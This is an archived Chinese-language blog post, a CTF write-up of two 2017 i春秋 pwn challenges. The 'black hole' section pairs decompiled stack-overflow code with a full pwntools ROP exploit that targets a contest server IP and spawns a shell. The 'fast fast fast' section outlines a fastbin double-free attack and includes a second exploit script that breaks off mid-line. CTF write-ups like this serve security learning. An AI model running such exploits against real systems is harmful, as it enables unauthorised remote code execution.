---
title: i 春秋-CTF-Pwn-2017-2 // Swings' Blog 浮生若梦
author: Swing
blog_name: Swings' Blog 浮生若梦
blog_url: https://bestwing.me/
source_url: https://bestwing.me/ichunqiu-CTF-Pwn-2017-2.html
published_at: '2017-02-27'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags: []
summary: 欠了一堆东西，得慢慢补了。整个二月份的百度杯我都没参加，事后分析了一下几个Pwn题。
license: 版权归原作者所有
content_hash: sha256:de1709f063cf9ef753526e30ef3a0f0a7d58201361ac1b15b33f00c8a2eec60a
---

> **原文标题**：i 春秋-CTF-Pwn-2017-2 // Swings' Blog 浮生若梦
> **作者 / 博客**：Swing（[Swings' Blog 浮生若梦](https://bestwing.me/)）
> **原文链接**：<https://bestwing.me/ichunqiu-CTF-Pwn-2017-2.html>
> **发布日期**：2017-02-27 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

BEGIN_PAYLOAD20170228

简单分析下这几个题目，具体调试我就不再截图了

# black hole

这个题目是Pxx师傅出的，考点大概是在没有leak，又没有libc的情况下如何去getshell吧。

## 我们看看IDA找到的地方。

我们先进主函数

```as
void __fastcall __noreturn main(__int64 a1, char **a2, char **a3)
{
  alarm(0x60u);
  while ( check() == 2333 )
    overflowme();
  exit_(0x60);
}
```

我们进入漏洞函数，我们基本可以看出来，这是一个很简单的栈溢出。

```as
size_t sub_4006CC()
{
  char ptr; // [sp+0h] [bp-10h]@1

  return fread(&ptr, 1uLL, 0x20uLL, stdin);
}
```

既然我们已经找到漏洞的地方，现在就是考虑如何去利用他，然后如何编写exp的事情了。问题，这个题目是没有leak的，于是我和muhe一起掉到了一个坑里->ret2dlresolve

正确的做法应该是:
不断ret到main函数，循环读取输入，写完payload之后，ret到ret这个gadgets，去执行ROP。
因为是动态链接x64的程序，所以ROP构造直接使用通型gadgets去构造。覆盖alarm@got最后一字节，爆破的手段，找到syscall…然后就是布置好寄存器，起shell了。

> 如果对通用型gadgets有问题，可以去看看蒸米的文章。过段时间，我复习的时候应该也会写个文章的。

### 最后exp

```python
from pwn import *
context.log_level = 'debug'
context.arch='amd64'
LOCAL = False
if LOCAL:
    p = process('black_hole')
else:
    #p = remote('127.0.0.1',10001)
    p = remote("106.75.66.195",11003)
main_addr = 0x0000000000400704
token = 2333
def write_stack(data):
    p.sendline(str(token))
    sleep(1)
    payload = data.rjust(0x18,'A') + p64(main_addr)
    sleep(1)
    p.send(payload)
gadget_1 = 0x00000000004007A6
gadget_2 = 0x0000000000400790

addr_got_read = 0x0000000000601028
addr_bss = 0x000000000601058
addr_got_alarm = 0x0000000000601020
def com_gadget(part1, part2, jmp2, arg1 = 0x0, arg2 = 0x0, arg3 = 0x0,Flag=True):
    if Flag:
        pl = p64(part1)   # part1 entry pop_rbx_pop_rbp_pop_r12_pop_r13_pop_r14_pop_r15_ret
        pl += p64(0)       # for junk
        pl += p64(0x0)     # rbx be 0x0
        pl += p64(0x1)     # rbp be 0x1
        pl += p64(jmp2)    # r12 jump to
        pl += p64(arg3)    # r13 -> rdx    arg3
        pl += p64(arg2)    # r14 -> rsi    arg2
        pl += p64(arg1)    # r15 -> edi    arg1
        pl += p64(part2)   # part2 entry will call [rbx + r12 + 0x8]
        return pl
    else:
        pl     = p64(0)       # for junk
        pl += p64(0x0)     # rbx be 0x0
        pl += p64(0x1)     # rbp be 0x1
        pl += p64(jmp2)    # r12 jump to
        pl += p64(arg3)    # r13 -> rdx    arg3
        pl += p64(arg2)    # r14 -> rsi    arg2
        pl += p64(arg1)    # r15 -> edi    arg1
        pl += p64(part2)   # part2 entry will call [rbx + r12 + 0x8]
        return pl
payload =  com_gadget(gadget_1,gadget_2,addr_got_read,arg1=0x0,arg2=addr_got_alarm,arg3=1)
payload += com_gadget(gadget_1,gadget_2,addr_got_read,arg1=0x0,arg2=addr_bss,arg3=0x3B,Flag=False)
payload += com_gadget(gadget_1,gadget_2,addr_bss+8,arg1=addr_bss,arg2=0x0,arg3=0x0,Flag=False)
def main():
    print payload
    for i in xrange(len(payload), 0, -8):
        print i
        write_stack(payload[i-8:i])

    sleep(1)
    raw_input('0x00000000004006F5 ')
    p.sendline(str(token))
    p.send("A"*0x18 + p64(0x00000000004006CB))
    sleep(1)
    off = 5
    p.send(str(off))  # ovwer write one byte
    sleep(1)
    payload2 = "/bin/sh\x00"
    payload2 += p64(0x0000000000400540)
    payload2 += (0x3B - len(payload2) - 1) * "A"
    p.sendline(payload2)
    p.interactive()
if __name__ == '__main__':
    main()
```

## fast fast fast

一个多重释放的题目，我想这个题目，用来做demo，写个double free的分析。
fastbin的利用，目标就是控制fd指针，然后分配到自己想要的地址，正好全局指针都在.bss。
程序的漏洞是double free。

```c
__int64 __fastcall delet(__int64 ptr)
{
  __int64 result; // rax@1
  free(*(_QWORD *)(ptr + 16));
  result = ptr;
  *(_QWORD *)ptr = 0LL;                         // set flag 0
  return result;
}
```

利用过程：

```
分配一个fastbin，然后释放掉
分配一个smallbin，然后释放fastbin(其实这里释放的是smallbin)
再次分配刚才释放掉的块(fastbin的菜单里)
编辑释放块，这里要伪造chunk
调用saysercrt()分配fastbin
分配的想要的块(得到一个.bss上的指针)
之后利用edit功能，可以完成任意地址读写
```

不过要注意的是，因为程序是静态连接的，我们需要得到一个任意地址读，所以我们选择覆盖
`.bss:00000000006C3750 __free_hook dq ? ; DATA XREF: ptmalloc_lock_all+CDr`
为
`.text:00000000004082A0 sub rsp, 0D8h ; Alternative name is '_IO_printf'`
由于开了NX
我们需要，ROP起shell(syscall那种)，要么mprotect改写内存属性执行写进去的sc。

```
#!/usr/bin/python
#edit by ysyy@NeSE
from pwn import *
from time import sleep
from sys import argv
from autorop import *

#s = remote('127.0.0.1',4545)
s = remote('106.75.66.195',11001)
#s = remote(lhost,lport,timeout=1.5)
#context.log_level = 'debug'
sleep(0.5)

def fastbin():
    s.sendline('1')
    s.recvuntil('3 : delet\n')

def normalchunk():
    s.sendline('2')
    s.recvuntil('3 : del
```

# 参考

wp <http://bbs.ichunqiu.com/thread-18979-1-1.html>
muhe博客 <http://o0xmuhe.me/2017/02/16/ichunqiu-CTF-2017-2/>

EOFCHECKSUM_OK
